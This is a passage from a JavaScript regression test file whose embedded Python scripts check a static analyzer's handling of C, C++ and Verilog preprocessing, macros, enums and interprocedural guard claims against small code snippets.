    and r7_imp["all_claims_satisfied"] is False
)

# M8: Indirect (*fp)() call AND C++ overloaded unary operator +s invalidate global d both before and inside sink
s8_fp = "int d;\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(void (*fp)(void)){ if(!ok(d))return; (*fp)(); note(d); }\\n"
s8_op_pre = "int d;\\nstruct S { int operator+() const { d = 20; return 0; } };\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(S s){ if(!ok(d))return; +s; note(d); }\\n"
s8_op_snk = "int d;\\nstruct S { int operator+() const { d = 20; return 0; } };\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(S s){ if(!ok(d))return; note((+s, d)); }\\n"
res["r18_m8_indirect_fp_and_cxx_operator_call"] = (
    cm(s8_fp, "d < 10")["claim_results"][1]["matched_by"] == "none"
    and cm(s8_op_pre, "d < 10", lang="cpp")["claim_results"][1]["matched_by"] == "none"
    and cm(s8_op_snk, "d < 10", lang="cpp", sink="note((+s, d));")["claim_results"][1]["matched_by"] == "none"
)

# M9 & M10: FieldDecl ID storage overlap — typedef union & C++ using alias invalidate overlapping flags,
# while unrelated anonymous union in struct preserves disjoint sibling flags!
s9_c = "#include <string.h>\\ntypedef union { int flags; int other; } U;\\nvoid r(U *p){ memset(p, 0, sizeof(*p)); }\\nvoid f(U *b){ r(b); b->other = 5; }\\n"
s9_cpp = "#include <cstring>\\nunion TU { int flags; int other; };\\nusing U = TU;\\nvoid r(U *p){ memset(p, 0, sizeof(*p)); }\\nvoid f(U *b){ r(b); b->other = 5; }\\n"
s10_struct = "#include <string.h>\\nstruct S { int flags; int other; union { int a; int b; }; };\\nvoid r(struct S *p){ memset(p, 0, sizeof(*p)); }\\nvoid f(struct S *b){ r(b); b->other = 5; }\\n"
s10_anon = "#include <string.h>\\nstruct S { int flags; int other; union { int a; int b; }; };\\nvoid r(struct S *p){ memset(p, 0, sizeof(*p)); }\\nvoid f(struct S *s){ r(s); s->a = 5; }\\n"
res["r18_m9_m10_field_id_storage_overlap"] = (
    cm(s9_c, "b->flags = 0;", lang="c", sink="b->other = 5;")["claim_results"][1]["matched_by"] == "none"
    and cm(s9_cpp, "b->flags = 0;", lang="cpp", sink="b->other = 5;")["claim_results"][1]["matched_by"] == "none"
    and cm(s10_struct, "b->flags = 0;", lang="c", sink="b->other = 5;")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s10_anon, "s->b = 0;", lang="c", sink="s->a = 5;")["claim_results"][1]["matched_by"] == "none"
    and cm(s10_anon, "s->flags = 0;", lang="c", sink="s->a = 5;")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M11: LLVM-verified noreturn accepts void (*stop(void))(void) __attribute__((noreturn)) and rejects returning fn-ptr-returning fn
s11_nr = "void (*stop(void))(void) __attribute__((noreturn));\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ if(!ok(d)) stop(); note(d); }\\n"
s11_ret = "typedef void (*NRFn)(void) __attribute__((noreturn));\\nNRFn get_nr(void);\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ if(!ok(d)) get_nr(); note(d); }\\n"
res["r18_m11_llvm_noreturn_declarator"] = (
    cm(s11_nr, "d < 10")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s11_ret, "d < 10")["claim_results"][1]["matched_by"] == "none"
)

# M12, M13, M14 & L2: Verilog no-whitespace include, double-backtick token-paste, definedness of function-like macro in ifdef, exact diagnostic reason
v12 = BT + 'include"v.inc"\\nmodule m; wire y = 0; endmodule\\n'
r12 = SEM.analyze_semantic(v12, [{"needle": "425", "must_be_absent": 1}], lang="verilog")
v13 = BT + "define JOIN foo" + BT + BT + "bar\\nmodule m; wire " + BT + "JOIN = 1; endmodule\\n"
r13 = SEM.analyze_semantic(v13, [{"needle": "foobar", "must_be_absent": 1}], lang="verilog")
v14 = BT + "define F(x) x\\n" + BT + "ifdef F\\nmodule m; wire a = 1; endmodule\\n" + BT + "else\\nmodule m; wire ONLY_IN_ELSE = 1; endmodule\\n" + BT + "endif\\n"
r14 = SEM.analyze_semantic(v14, [{"needle": "ONLY_IN_ELSE", "must_be_absent": 0}], lang="verilog")
d14 = [d for d in r14["diagnostics"] if d.get("code") == "VERILOG_INCOMPLETE_MACRO_EXPANSION"]
res["r18_m12_m13_m14_l2_verilog_completeness"] = (
    any("verilog_include_directive" in (d.get("reasons") or []) for d in r12["diagnostics"])
    and r12["claim_results"][0]["matched_by"] == "incomplete_macro_expansion_refused"
    and r12["all_claims_satisfied"] is False
    and any("verilog_token_paste_unsupported" in (d.get("reasons") or []) for d in r13["diagnostics"])
    and r13["claim_results"][0]["matched_by"] == "incomplete_macro_expansion_refused"
    and r13["all_claims_satisfied"] is False
    and r14["all_claims_satisfied"] is False
    and r14["claim_results"][0]["matched_by"] == "none"
    and len(d14) == 1
    and "verilog_function_like_macro" in (d14[0].get("reasons") or [])
    and "depth or cycle" not in d14[0].get("detail", "")
)

# L1: Empty-stream SHA-256 enforced on 0-byte streams
bad_sha_tr = [{
    "run_index": 0, "target_started": True, "infra_error": True, "exit_code": -9,
    "timed_out": False, "reproduced_fault": False, "sanitizer_attributed": False,
    "sanitizer_kind": "INFRA_OUTPUT_LIMIT", "fault_class": "runner-stream-cap-killed", "stage_level": 0,
    "stdout_bytes": EW.MAX_STREAM_BYTES, "stderr_bytes": 0, "stdout_truncated": True, "stderr_truncated": False,
    "stdout_sha256": "1"*64, "stderr_sha256": "0"*64,
}]
ok_sha_tr = copy.deepcopy(bad_sha_tr)
ok_sha_tr[0]["stderr_sha256"] = EMPTY_SHA
e_bad_s, _, _, _ = EW._validate_transcript_list(bad_sha_tr, 1, label="run_transcripts", allow_s4=True, witness_mode="c_asan_ubsan")
e_ok_s, _, _, _ = EW._validate_transcript_list(ok_sha_tr, 1, label="run_transcripts", allow_s4=True, witness_mode="c_asan_ubsan")
res["r18_l1_empty_stream_sha256"] = bool(e_bad_s) and (e_ok_s == "")

print(json.dumps(res))
`));
  const expectedR18Keys = [
    "r18_m1_default_arg_and_var_template",
    "r18_m2_host_abi_limits_and_stdint",
    "r18_m3_pinned_c11_and_cpp17",
    "r18_m4_wundef_refuses_absence",
    "r18_m5_left_assoc_macro_arith",
    "r18_m6_scoped_named_constants",
    "r18_m7_implicit_enumerator",
    "r18_m8_indirect_fp_and_cxx_operator_call",
    "r18_m9_m10_field_id_storage_overlap",
    "r18_m11_llvm_noreturn_declarator",
    "r18_m12_m13_m14_l2_verilog_completeness",
    "r18_l1_empty_stream_sha256",
  ];
  for (const k of expectedR18Keys) {
    assert.equal(out[k], true, `R18 regression failed: ${k}`);
  }
});

test("Phase 18 Review R19 regression suite (R19-M1..M18, R19-L1..L3 compiler-oracle paired controls)", () => {
  const out = JSON.parse(py(`
import json, subprocess
from vericull import semantic as SEM

res = {}
BT = chr(96)
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: Default args tracked per evaluated CXXDefaultArgExpr (including ctors; unused 1st default not counted!)
s1_ctor = "int note(int);\\nint ok(int x){return x<10;}\\nint d = 99;\\nstruct S { S(int x = note(d)) { (void)x; } };\\nvoid f(int d){ if(!ok(d))return; S s; note(d); }\\n"
s1_unused1 = "int note(int);\\nint ok(int x){return x<10;}\\nint d = 99;\\nvoid g(int a = note(d), int b = 1) { (void)a; (void)b; }\\nvoid f(int d){ if(!ok(d))return; g(2); note(d); }\\n"
r1_ctor = cm(s1_ctor, "d < 10", lang="cpp", sink="note(d)")
r1_u1 = cm(s1_unused1, "d < 10", lang="cpp", sink="note(d)")
res["r19_m1_default_arg_per_evaluated_arg_and_ctor"] = (
    len(r1_ctor["interprocedural"]["sinks_found"]) == 2
    and r1_ctor["claim_results"][1]["matched_by"] == "none"
    and len(r1_u1["interprocedural"]["sinks_found"]) == 1
    and r1_u1["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M2: Uninstantiated VarTemplatePartialSpecializationDecl does NOT create phantom sink; instantiated one DOES
s2_uninst = "int note(int);\\nint ok(int x){return x<10;}\\nint d = 99;\\ntemplate<class T> int vt = note(d);\\ntemplate<class T> int vt<T*> = note(d);\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s2_inst   = "int note(int);\\nint ok(int x){return x<10;}\\nint d = 99;\\ntemplate<class T> int vt = note(d);\\ntemplate<class T> int vt<T*> = note(d);\\nint u = vt<int*>;\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
r2_un = cm(s2_uninst, "d < 10", lang="cpp", sink="note(d)")
r2_in = cm(s2_inst, "d < 10", lang="cpp", sink="note(d)")
res["r19_m2_var_template_partial_spec_instantiation"] = (
    len(r2_un["interprocedural"]["sinks_found"]) == 1
    and r2_un["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and len(r2_in["interprocedural"]["sinks_found"]) == 2
    and r2_in["claim_results"][1]["matched_by"] == "none"
)

# M3, M4, M5: Real Clang <stdint.h> int64_t identity matches host _Generic AND real <inttypes.h> defines PRId64
probe_i64 = subprocess.check_output(
    [SEM._resolve_host_clang() if sys.platform.startswith("linux") else "/usr/bin/clang", "-std=c11", "-E", "-x", "c", "-"],
    input=b"#include <stdint.h>\\nint x = _Generic((int64_t)0, long long: 1, long: 2);\\n",
).decode()
# Run actual Clang to see whether host int64_t is long long or long
s3_gen = "#include <stdint.h>\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ if(!ok(d))return; note(d); }\\nvoid g(int d){ _Generic((int64_t)0, long long: note(d), long: (void)0); }\\n"
rc_ll = subprocess.run([SEM._resolve_host_clang() if sys.platform.startswith("linux") else "/usr/bin/clang", "-std=c11", "-fsyntax-only", "-x", "c", "-"], input=b"#include <stdint.h>\\n_Static_assert(_Generic((int64_t)0, long long: 1, default: 0), \\"\\");\\n").returncode
r3_gen = cm(s3_gen, "d < 10", lang="c", sink="note(d)")
s4_intt = "#include <inttypes.h>\\n#ifdef PRId64\\nint has_prid64 = 1;\\n#endif\\n"
r4_intt = SEM.analyze_semantic(s4_intt, [{"needle": "has_prid64", "must_be_absent": 1}], lang="c")
res["r19_m3_m4_m5_real_std_headers_int64_and_inttypes"] = (
    (len(r3_gen["interprocedural"]["sinks_found"]) == (2 if rc_ll == 0 else 1))
    and r4_intt["claim_results"][0]["matched_by"] == "literal_active"
    and r4_intt["all_claims_satisfied"] is False
)

# M6: C11 trigraph ??/ at end of // comment splices next line into comment (C11 only; C++17 ignores trigraphs)
s6_c11 = "// comment ??/\\nint hidden_by_trigraph = 1;\\nint visible = 2;\\n"
r6_c11 = SEM.analyze_semantic(s6_c11, [{"needle": "hidden_by_trigraph", "must_be_absent": 0}], lang="c")
r6_cpp = SEM.analyze_semantic(s6_c11, [{"needle": "hidden_by_trigraph", "must_be_absent": 0}], lang="cpp")
res["r19_m6_c11_trigraph_phase1"] = (
    r6_c11["all_claims_satisfied"] is False
    and r6_c11["claim_results"][0]["matched_by"] == "none"
    and r6_cpp["all_claims_satisfied"] is True
    and r6_cpp["claim_results"][0]["matched_by"] == "literal_active"
)

# M7: Macro token substitution (#define A 1+1; #define LIMIT A*5 -> 1+1*5 == 6, NOT 10)
s7_bad = "#define A 1+1\\n#define LIMIT A*5\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s7_ok  = "#define A 1+1\\n#define LIMIT A*5\\nvoid note(int);\\nint ok(int x){return x < 6;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r19_m7_macro_token_precedence"] = (
    cm(s7_bad, "d < LIMIT")["claim_results"][1]["matched_by"] == "none"
    and cm(s7_ok, "d < LIMIT")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M8: Exact macro/include/undef state AT sink point (post-sink #define A 10, post-sink #include <limits.h>, post-sink #undef LIMIT)
s8_def_bad = "enum { A = 1 };\\n#define LIMIT A\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n#define A 10\\n"
s8_def_ok  = "enum { A = 1 };\\n#define LIMIT A\\nvoid note(int);\\nint ok(int x){return x < 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n#define A 10\\n"
s8_inc_bad = "enum { MB_LEN_MAX = 1 };\\nvoid note(int);\\nint ok(int x){return x < 6;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n#include <limits.h>\\n"
s8_undef_ok = "#define LIMIT 10\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n#undef LIMIT\\n"
res["r19_m8_exact_sink_point_macro_history"] = (
    cm(s8_def_bad, "d < LIMIT")["claim_results"][1]["matched_by"] == "none"
    and cm(s8_def_ok, "d < LIMIT")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s8_inc_bad, "d < MB_LEN_MAX")["claim_results"][1]["matched_by"] == "none"
    and cm(s8_undef_ok, "d < LIMIT")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M9: Closed inner block local enum LIMIT=10 does NOT leak past closing brace
s9_bad = "enum { LIMIT = 1 };\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){ { enum { LIMIT = 10 }; (void)LIMIT; } if(!ok(d))return; note(d); }\\n"
s9_ok  = "enum { LIMIT = 1 };\\nvoid note(int);\\nint ok(int x){return x < 1;}\\nvoid f(int d){ { enum { LIMIT = 10 }; (void)LIMIT; } if(!ok(d))return; note(d); }\\n"
res["r19_m9_closed_block_scope_end"] = (
    cm(s9_bad, "d < LIMIT")["claim_results"][1]["matched_by"] == "none"
    and cm(s9_ok, "d < LIMIT")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M10: Attributed explicit enumerator (O=9, LIMIT __attribute__((unused)) = 1 -> LIMIT == 1, NOT 10)
s10_bad = "enum { O = 9, LIMIT __attribute__((unused)) = 1 };\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s10_ok  = "enum { O = 9, LIMIT __attribute__((unused)) = 1 };\\nvoid note(int);\\nint ok(int x){return x < 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r19_m10_attributed_explicit_enumerator"] = (
    cm(s10_bad, "d < LIMIT")["claim_results"][1]["matched_by"] == "none"
    and cm(s10_ok, "d < LIMIT")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M11: Unsigned C++ enum underlying type refuses signed int helper for d < A
s11_bad = "enum : unsigned { A = 0 };\\nvoid note(int);\\nint ok(int x){return x < 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r19_m11_unsigned_enum_comparison"] = (
    cm(s11_bad, "d < A", lang="cpp")["claim_results"][1]["matched_by"] == "none"
)

# M12: Narrow unsigned char A=16 promotes to int before multiplication (A*A == 256, NOT 0)
s12_bad = "const unsigned char A = 16;\\nvoid note(unsigned int);\\nint ok(unsigned int x){return x > 0U;}\\nvoid f(unsigned int d){if(!ok(d))return; note(d);}\\n"
s12_ok  = "const unsigned char A = 16;\\nvoid note(unsigned int);\\nint ok(unsigned int x){return x < 256U;}\\nvoid f(unsigned int d){if(!ok(d))return; note(d);}\\n"
res["r19_m12_narrow_int_promotion"] = (
    cm(s12_bad, "d > (A * A)")["claim_results"][1]["matched_by"] == "none"
    and cm(s12_ok, "d < (A * A)")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M13: Shift expression inside claim comparison (d < (1 << 3))
s13_ok = "void note(int);\\nint ok(int x){return x < 8;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r19_m13_claim_shift_expr"] = (
    cm(s13_ok, "d < (1 << 3)")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M14: C++ CXXTemporaryObjectExpr S{} between guard and sink invalidates global d
s14_bad = "int d;\\nstruct S { S() { d = 20; } };\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid f(){ if(!ok(d))return; S{}; note(d); }\\n"
res["r19_m14_cxx_temp_object_invalidates_global"] = (
    cm(s14_bad, "d < 10", lang="cpp")["claim_results"][1]["matched_by"] == "none"
)

# M15: LLVM noreturn 1-to-1 linkage identity does NOT collide between stop (noreturn) and _stop (returning)
s15_bad = "void stop(void) __attribute__((noreturn));\\nvoid _stop(void);\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid use_stop(void){ stop(); }\\nvoid f(int d){ if(!ok(d)) _stop(); note(d); }\\n"
s15_ok  = "void stop(void) __attribute__((noreturn));\\nvoid _stop(void);\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){ if(!ok(d)) stop(); note(d); }\\n"
res["r19_m15_llvm_noreturn_no_underscore_collision"] = (
    cm(s15_bad, "d < 10")["claim_results"][1]["matched_by"] == "none"
    and cm(s15_ok, "d < 10")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M16, M17, M18 & L2: Verilog poisoned macro clear, post-include macro refusal, multiline continuation blanking, pre-include certainty
v16 = BT + "define X OLD\\n" + BT + "define X NEW" + BT + BT + "NAME\\nmodule m; wire " + BT + "X = 1; endmodule\\n"
r16 = SEM.analyze_semantic(v16, [{"needle": "OLD", "must_be_absent": 0}], lang="verilog")
v17 = BT + "define X OLD\\n" + BT + 'include "override.vh"\\nmodule m; wire ' + BT + "X = 1; endmodule\\n"
r17 = SEM.analyze_semantic(v17, [{"needle": "OLD", "must_be_absent": 0}], lang="verilog")
v18 = BT + "define MULTI 1 \\\\\\n  CONTINUATION_ONLY_MARKER\\nmodule m; wire y = 0; endmodule\\n"
r18 = SEM.analyze_semantic(v18, [{"needle": "CONTINUATION_ONLY_MARKER", "must_be_absent": 0}], lang="verilog")
vl2 = "module early_ok; endmodule\\n" + BT + 'include "later.vh"\\n' + BT + "ifdef FOO\\nmodule late_unc; endmodule\\n" + BT + "endif\\n"
rl2_early = SEM.analyze_semantic(vl2, [{"needle": "early_ok", "must_be_absent": 0}], lang="verilog")
rl2_late  = SEM.analyze_semantic(vl2, [{"needle": "late_unc", "must_be_absent": 0}], lang="verilog")
res["r19_m16_m17_m18_l2_verilog_positive_soundness"] = (
    r16["all_claims_satisfied"] is False
    and r16["claim_results"][0]["matched_by"] == "none"
    and r17["all_claims_satisfied"] is False
    and r17["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
    and r18["all_claims_satisfied"] is False
    and r18["claim_results"][0]["matched_by"] == "none"
    and rl2_early["all_claims_satisfied"] is True
    and rl2_early["claim_results"][0]["matched_by"] == "literal_active"
    and rl2_late["all_claims_satisfied"] is False
)

# L1 / R20-L2: Deeply nested parentheses in unused 150-paren macro, used 150-paren macro, direct evaluator call, AND direct nested claim expression (within VC-R01 63-byte needle limit)
deep = "(" * 150 + "7" + ")" * 150
deep_claim = "(" * 28 + "7" + ")" * 28
sl1 = f"#define UNUSED_DEEP {deep}\\n#define DEEP {deep}\\nvoid note(int);\\nint ok(int x){{return x < 7;}}\\nvoid f(int d){{if(!ok(d))return; note(d);}}\\n"
rl1_used = cm(sl1, "d < DEEP")
rl1_direct = cm(sl1, f"d < {deep_claim}")
rl1_unused = SEM.analyze_semantic(f"#define UNUSED_DEEP {deep}\\nint ok_marker = 1;\\n", [{"needle": "ok_marker", "must_be_absent": 0}], lang="c")
rl1_eval_capped = (SEM._eval_c_const_expr_full(deep) is None)
res["r19_l1_deep_paren_no_recursion_error"] = (
    rl1_used["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and rl1_direct["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and rl1_unused["all_claims_satisfied"] is True
    and rl1_eval_capped is True
)

print(json.dumps(res))
`));
  const expectedR19Keys = [
    "r19_m1_default_arg_per_evaluated_arg_and_ctor",
    "r19_m2_var_template_partial_spec_instantiation",
    "r19_m3_m4_m5_real_std_headers_int64_and_inttypes",
    "r19_m6_c11_trigraph_phase1",
    "r19_m7_macro_token_precedence",
    "r19_m8_exact_sink_point_macro_history",
    "r19_m9_closed_block_scope_end",
    "r19_m10_attributed_explicit_enumerator",
    "r19_m11_unsigned_enum_comparison",
    "r19_m12_narrow_int_promotion",
    "r19_m13_claim_shift_expr",
    "r19_m14_cxx_temp_object_invalidates_global",
    "r19_m15_llvm_noreturn_no_underscore_collision",
    "r19_m16_m17_m18_l2_verilog_positive_soundness",
    "r19_l1_deep_paren_no_recursion_error",
  ];
  for (const k of expectedR19Keys) {
    assert.equal(out[k], true, `R19 regression failed: ${k}`);
  }
});

test("Phase 18 Review R20 regression suite (R20-M1..M10, R20-L1..L2 two-stage whole-claim AST & Verilog controls)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
BT = chr(96)
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: C11 trigraph conversion runs ONCE before Phase 2 line splicing (spliced ?? + = MUST NOT become #)
s1_tri = "#if '??\\\\\\n=' == '#'\\nint WRONG = 1;\\n#else\\nint RIGHT = 1;\\n#endif\\n"
r1_tri_w = SEM.analyze_semantic(s1_tri, [{"needle": "WRONG", "must_be_absent": 0}], lang="c")
r1_tri_r = SEM.analyze_semantic(s1_tri, [{"needle": "RIGHT", "must_be_absent": 0}], lang="c")
res["r20_m1_c11_trigraph_single_phase1"] = (
    r1_tri_w["all_claims_satisfied"] is False
    and r1_tri_r["all_claims_satisfied"] is True
    and r1_tri_r["claim_results"][0]["matched_by"] == "literal_active"
)

# M2: Probe preserves exact physical __LINE__ (sink on line 4 -> d < 4 credited, d < 5 NOT credited)
s2_bad = "void note(int);\\nint ok(int x){return x < 5;}\\nvoid f(int d){\\n  if(!ok(d))return; note(d);\\n}\\n"
s2_ok  = "void note(int);\\nint ok(int x){return x < 4;}\\nvoid f(int d){\\n  if(!ok(d))return; note(d);\\n}\\n"
res["r20_m2_probe_exact_line_number"] = (
    cm(s2_bad, "d < __LINE__")["claim_results"][1]["matched_by"] == "none"
    and cm(s2_ok, "d < __LINE__")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M3: Probe Stage 1 preprocesses WITHOUT -O1 so #ifdef __OPTIMIZE__ matches semantic preprocessing
s3_opt_bad = "#ifdef __OPTIMIZE__\\n#define LIM 10\\n#else\\n#define LIM 1\\n#endif\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s3_opt_ok  = "#ifdef __OPTIMIZE__\\n#define LIM 10\\n#else\\n#define LIM 1\\n#endif\\nvoid note(int);\\nint ok(int x){return x < 1;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r20_m3_probe_same_preproc_no_optimize_drift"] = (
    cm(s3_opt_bad, "d < LIM")["claim_results"][1]["matched_by"] == "none"
    and cm(s3_opt_ok, "d < LIM")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M4: Whole expanded claim AST rejects precedence capture (#define LIM 2 & 0 -> (d < 2) & 0) while allowing d < (LIM)
s4_prec = "#define LIM 2 & 0\\nvoid note(int);\\nint ok(int x){return x < 0;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r20_m4_whole_claim_precedence_ast"] = (
    cm(s4_prec, "d < LIM")["claim_results"][1]["matched_by"] == "none"
    and cm(s4_prec, "d < (LIM)")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M5: Wide >64-bit __int128 constant (2^80 + 7) refused instead of truncating to 7
s5_i128 = "const __int128 LIM = (((__int128)1) << 80) + 7;\\nvoid note(int);\\nint ok(int x){return x == 7;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r20_m5_refuse_int128_truncation"] = (
    cm(s5_i128, "d == LIM")["claim_results"][1]["matched_by"] == "none"
)

# M6: C++ overloaded operator<(int, E) refused by whole-claim built-in BinaryOperator check
s6_ovl = "enum E { LIM = 10 };\\nbool operator<(int, E) { return false; }\\nvoid note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r20_m6_cpp_overloaded_comparison_refused"] = (
    cm(s6_ovl, "d < LIM", lang="cpp")["claim_results"][1]["matched_by"] == "none"
)

# M7: Unrelated undeclared claim alongside 14 guarded sinks MUST NOT change valid claim d < LIM from credited to none!
fns_14 = "\\n".join(f"void f{i}(int d){{ if(!ok(d))return; note(d); }}" for i in range(14))
s7_14 = "#define LIM 8\\nvoid note(int);\\nint ok(int x){return x < 8;}\\n" + fns_14 + "\\n"
r7_alone = SEM.analyze_semantic(s7_14, [{"needle": "note(d);", "must_be_absent": 0}, {"needle": "d < LIM", "must_be_absent": 1}], lang="c")
r7_with_bad = SEM.analyze_semantic(s7_14, [
    {"needle": "note(d);", "must_be_absent": 0},
    {"needle": "d < LIM", "must_be_absent": 1},
    {"needle": "d < UNDECLARED_XYZ", "must_be_absent": 1},
], lang="c")
res["r20_m7_per_claim_isolation_no_cross_claim_flip"] = (
    r7_alone["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r7_with_bad["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r7_with_bad["all_claims_satisfied"] is False
)

# M8: Poisoned Verilog function-like macro blanks discarded argument AND transitive object-like wrapper
v8_direct = BT + "define F(a) 0\\nmodule m; wire x = " + BT + "F(DISCARDED_ARG); endmodule\\n"
v8_wrap   = BT + "define F(a) 0\\n" + BT + "define W " + BT + "F(WRAP_DISCARDED)\\nmodule m; wire x = " + BT + "W; endmodule\\n"
r8_d = SEM.analyze_semantic(v8_direct, [{"needle": "DISCARDED_ARG", "must_be_absent": 0}], lang="verilog")
r8_w = SEM.analyze_semantic(v8_wrap, [{"needle": "WRAP_DISCARDED", "must_be_absent": 0}], lang="verilog")
res["r20_m8_verilog_poisoned_fn_macro_args_and_wrapper"] = (
    r8_d["all_claims_satisfied"] is False
    and r8_d["claim_results"][0]["matched_by"] == "none"
    and r8_w["all_claims_satisfied"] is False
    and r8_w["claim_results"][0]["matched_by"] == "none"
)

# M9: Mid-line Verilog compiler directive after source token (module m; define X MARKER) is NOT active text
v9_mid = "module m; " + BT + "define X HIDDEN_MIDLINE_DEF\\nwire y = 1; endmodule\\n"
r9_mid = SEM.analyze_semantic(v9_mid, [{"needle": "HIDDEN_MIDLINE_DEF", "must_be_absent": 0}], lang="verilog")
r9_mod = SEM.analyze_semantic(v9_mid, [{"needle": "module m;", "must_be_absent": 0}], lang="verilog")
res["r20_m9_verilog_midline_directive"] = (
    r9_mid["all_claims_satisfied"] is False
    and r9_mid["claim_results"][0]["matched_by"] == "none"
    and r9_mod["all_claims_satisfied"] is True
)

# M10: SystemVerilog predefined __LINE__ takes TRUE arm (never certifying else arm); unknown __ICARUS__ refuses else arm
v10_line = BT + "ifdef __LINE__\\nmodule right_arm; endmodule\\n" + BT + "else\\nmodule wrong_arm; endmodule\\n" + BT + "endif\\n"
v10_tool = BT + "ifdef __ICARUS__\\nmodule ic_arm; endmodule\\n" + BT + "else\\nmodule non_ic_arm; endmodule\\n" + BT + "endif\\n"
r10_w = SEM.analyze_semantic(v10_line, [{"needle": "wrong_arm", "must_be_absent": 0}], lang="verilog")
r10_r = SEM.analyze_semantic(v10_line, [{"needle": "right_arm", "must_be_absent": 0}], lang="verilog")
r10_t = SEM.analyze_semantic(v10_tool, [{"needle": "non_ic_arm", "must_be_absent": 0}], lang="verilog")
res["r20_m10_verilog_predefined_macros"] = (
    r10_w["all_claims_satisfied"] is False
    and r10_r["all_claims_satisfied"] is True
    and r10_t["all_claims_satisfied"] is False
    and r10_t["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
)

# L1: Stale -undef -nostdinc wording removed from module docstring
res["r20_l1_docstring_accurate"] = ("-undef -nostdinc" not in (SEM.__doc__ or ""))

print(json.dumps(res))
`));
  const expectedR20Keys = [
    "r20_m1_c11_trigraph_single_phase1",
    "r20_m2_probe_exact_line_number",
    "r20_m3_probe_same_preproc_no_optimize_drift",
    "r20_m4_whole_claim_precedence_ast",
    "r20_m5_refuse_int128_truncation",
    "r20_m6_cpp_overloaded_comparison_refused",
    "r20_m7_per_claim_isolation_no_cross_claim_flip",
    "r20_m8_verilog_poisoned_fn_macro_args_and_wrapper",
    "r20_m9_verilog_midline_directive",
    "r20_m10_verilog_predefined_macros",
    "r20_l1_docstring_accurate",
  ];
  for (const k of expectedR20Keys) {
    assert.equal(out[k], true, `R20 regression failed: ${k}`);
  }
});

test("Phase 18 Review R21 regression suite (R21-M1..M10 single-expansion AST/LLVM & Verilog taint controls)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
BT = chr(96)
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: Stage 2 also disables trigraphs (spliced ?? + = in macro char const MUST NOT equal 35 '#')
s1_m1 = "#define LIM '??\\\\\\n='\\nvoid note(int);\\nint ok(int x){return x == 35;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r21_m1_stage2_no_trigraph_reconvert"] = (
    cm(s1_m1, "d == LIM")["claim_results"][1]["matched_by"] == "none"
)

# M2: Spliced #if and spliced identifier preserve exact physical __LINE__
